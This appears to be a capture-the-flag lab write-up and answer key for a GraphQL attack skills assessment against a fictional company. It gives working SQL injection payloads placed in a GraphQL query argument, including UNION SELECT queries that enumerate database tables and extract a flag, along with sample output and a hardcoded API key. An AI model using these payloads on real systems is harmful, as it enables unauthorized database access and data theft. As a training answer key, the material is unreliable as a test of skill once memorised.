
---
## Scenario

The tech company `Recovera Systems` has commissioned an external penetration test of its backend GraphQL API after taking its public website offline for maintenance in response to a recent security incident. Although the user-facing portion of the platform is temporarily disabled, the underlying GraphQL API remains fully active. The client wants to ensure that no vulnerabilities in its schema design, query handling, or data-exposure logic contributed to the breach or could enable future compromise once the site is restored. Try to apply the techniques learned in this module to identify and assess any vulnerabilities before the company re-enables the website.


# Assessment

**Walkthrough:** https://orion7715.medium.com/attacking-graphql-skills-assessment-41bc2c630180

**Answer:** SQL injection in last name found 
```
{  
  customerByName(lastName: "Saw'yer -- -",apiKey: "0711a879ed751e63330a78a4b195bbad") {  
    id  
    firstName  
    lastName  
    address  
  }  
}
```

This query reveals the flag table:

```
{  
  customerByName(lastName: "Saw' UNION SELECT 1,GROUP_CONCAT(table_name),3,4 FROM information_schema.tables WHERE table_schema=database() -- -",apiKey: "0711a879ed751e63330a78a4b195bbad") {  
    id  
    firstName  
    lastName  
    address  
  }  
}
```

```json
{  
  "data": {  
    "customerByName": {  
      "id": "Q3VzdG9tZXJPYmplY3Q6MQ==",  
      "firstName": "employee,product,flag,customer,api_key",  
      "lastName": "3",  
      "address": "4"  
    }  
  }  
}
```

Retrieve the flag:

```
{  
  customerByName(lastName: "Saw' UNION SELECT 1,GROUP_CONCAT(flag),3,4 FROM flag -- -",apiKey: "0711a879ed751e63330a78a4b195bbad") {  
    id  
    firstName  
    lastName  
    address  
  }  
}
```